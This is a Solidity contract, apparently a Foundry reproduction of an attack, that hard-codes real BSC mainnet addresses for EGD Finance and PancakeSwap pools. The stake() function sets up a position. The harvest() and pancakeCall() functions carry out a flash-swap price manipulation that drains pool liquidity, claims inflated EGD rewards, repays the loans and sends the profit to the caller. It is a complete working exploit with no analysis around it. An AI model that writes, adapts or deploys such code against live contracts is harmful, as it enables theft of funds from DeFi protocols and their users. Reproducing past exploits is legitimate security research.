// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;
import {console} from "forge-std/Test.sol";


    struct UserSlot {
        uint totalQuota;
        uint stakeTime;
        uint leftQuota;
        uint claimTime;
        uint rates;
        uint claimedQuota;
    }

        struct UserInfo {
        uint totalAmount;
        uint totalClaimed;
        uint[] userStakeList;
        address invitor;
        bool isRefer;
        uint refer;
        uint referReward;
    }
interface IEGDFinance {
     function calculateAll(address addr) external view returns (uint);
     function claimAllReward() external;
     function bond(address invitor) external payable;
     function stake(uint amount) external;
     function checkUserStakeList(address addr) external view returns (uint[] memory) ;
     function calculateReward(address addr, uint slot) external view returns (uint);
     function userSlot(address addr, uint slot) external view returns (UserSlot memory);
     function userInfo(address addr) external view returns (UserInfo memory);
}
interface IEGDToken {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IUSDT {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}
interface ICakeLP {
    function balanceOf(address account) external view returns (uint256);
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
}
interface IPancakeSwapV2Router {
    function swapExactTokensForTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external returns (uint[] memory amounts);

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function swapETHForExactTokens(
        uint amountOut,
        address[] calldata path,
        address to,
        uint deadline
    ) external payable returns (uint[] memory amounts);
}



contract Reproduce {

    address EGD_FINANCE = 0x34Bd6Dba456Bc31c2b3393e499fa10bED32a9370;
    address EGD_TOKEN = 0x202b233735bF743FA31abb8f71e641970161bF98;
    address cake_LP_EGD_USDT = 0xa361433E409Adac1f87CDF133127585F8a93c67d;
    address USDT = 0x55d398326f99059fF775485246999027B3197955;
    address WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address cake_LP_USDT_WBNB = 0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;
    address pancakeSwapV2Router = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    address invitor = 0x659b136c49Da3D9ac48682D02F7BD8806184e218;


    function stake() public payable{
        IEGDFinance egdFinance = IEGDFinance(EGD_FINANCE);
        egdFinance.bond(invitor);
        IPancakeSwapV2Router router = IPancakeSwapV2Router(pancakeSwapV2Router);
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = USDT;
        router.swapETHForExactTokens{value: 0.5 ether}(100 ether, path, address(this), block.timestamp + 300);
        IUSDT usdt = IUSDT(USDT);
        usdt.approve(EGD_FINANCE, 100 ether);
        egdFinance.stake(100 ether);
        uint[] memory stakeList = egdFinance.checkUserStakeList(address(this));
        console.log("User stake list length:", stakeList.length);
        for (uint i = 0; i < stakeList.length; i++) {
            console.log("User stake list[%d]:", i, stakeList[i]);
        }

        UserSlot memory userSlot = egdFinance.userSlot(address(this), stakeList[0]);
        console.log("User totalQuota:", userSlot.totalQuota);
        console.log("User stakeTime:", userSlot.stakeTime);
        console.log("User leftQuota:", userSlot.leftQuota);
        console.log("User claimTime:", userSlot.claimTime);
        console.log("User rates:", userSlot.rates);
        console.log("User claimedQuota:", userSlot.claimedQuota);
        uint reward = egdFinance.calculateReward(address(this), stakeList[0]);
        console.log("User reward:", reward);

    }
 
 function harvest() public {
    IEGDFinance egdFinance = IEGDFinance(EGD_FINANCE);
    uint amount = egdFinance.calculateAll(address(this));
    IEGDToken egdToken = IEGDToken(EGD_TOKEN);

    uint balanceBefore_cake_LP_EGD_USDT = egdToken.balanceOf(cake_LP_EGD_USDT);

    uint balanceBefore_EGDFinance = egdToken.balanceOf(EGD_FINANCE);

    IUSDT usdt = IUSDT(USDT);
    uint USDTbalanceBefore_cake_LP = usdt.balanceOf(cake_LP_EGD_USDT);

    ICakeLP cakeLP_USDT_WBNB = ICakeLP(cake_LP_USDT_WBNB);
    cakeLP_USDT_WBNB.swap(2000000000000000000000, 0, address(this), "0x0000");
    /////////////TAKE THE REWARD//////////////////////
    usdt.transfer(msg.sender, usdt.balanceOf(address(this)));
    if (address(this).balance > 0) {
        payable(msg.sender).transfer(address(this).balance);
    }
    }

    function pancakeCall(address sender, uint amount0, uint amount1, bytes calldata data) external {
        IEGDToken egdToken = IEGDToken(EGD_TOKEN);
        IEGDFinance egdFinance = IEGDFinance(EGD_FINANCE);
        if (msg.sender == cake_LP_USDT_WBNB) {
            ICakeLP cakeLP_EGD_USDT = ICakeLP(cake_LP_EGD_USDT);
            console.log("cakeLP_EGD_USDT balance before swap:", IUSDT(USDT).balanceOf(cake_LP_EGD_USDT));
            cakeLP_EGD_USDT.swap(0, 424_456_221_210_335_857_574_110, address(this),"0x00");

            egdToken.approve(pancakeSwapV2Router, egdToken.balanceOf(address(this)));

            IPancakeSwapV2Router router = IPancakeSwapV2Router(pancakeSwapV2Router);
            address[] memory path = new address[](2);
            path[0] = EGD_TOKEN;
            path[1] = USDT;
            router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                egdToken.balanceOf(address(this)),
                1,
                path,
                address(this),
                block.timestamp + 300
            );

            IUSDT usdt = IUSDT(USDT);
            usdt.transfer(address(cake_LP_USDT_WBNB), 2010000000000000000000);
            usdt.transfer(msg.sender, usdt.balanceOf(address(this)));

            return;
        }
        if (msg.sender == cake_LP_EGD_USDT) {
            console.log("EGD balance before claiming:", IEGDToken(EGD_TOKEN).balanceOf(address(this)));
        

            egdFinance.claimAllReward();

            IUSDT usdt = IUSDT(USDT);
            console.log("USDT balance after claiming:", usdt.balanceOf(address(this)));
            usdt.transfer(address(cake_LP_EGD_USDT), 425_729_589_873_966_865_146_832);
            return;
        }
    }

    receive() external payable {}
}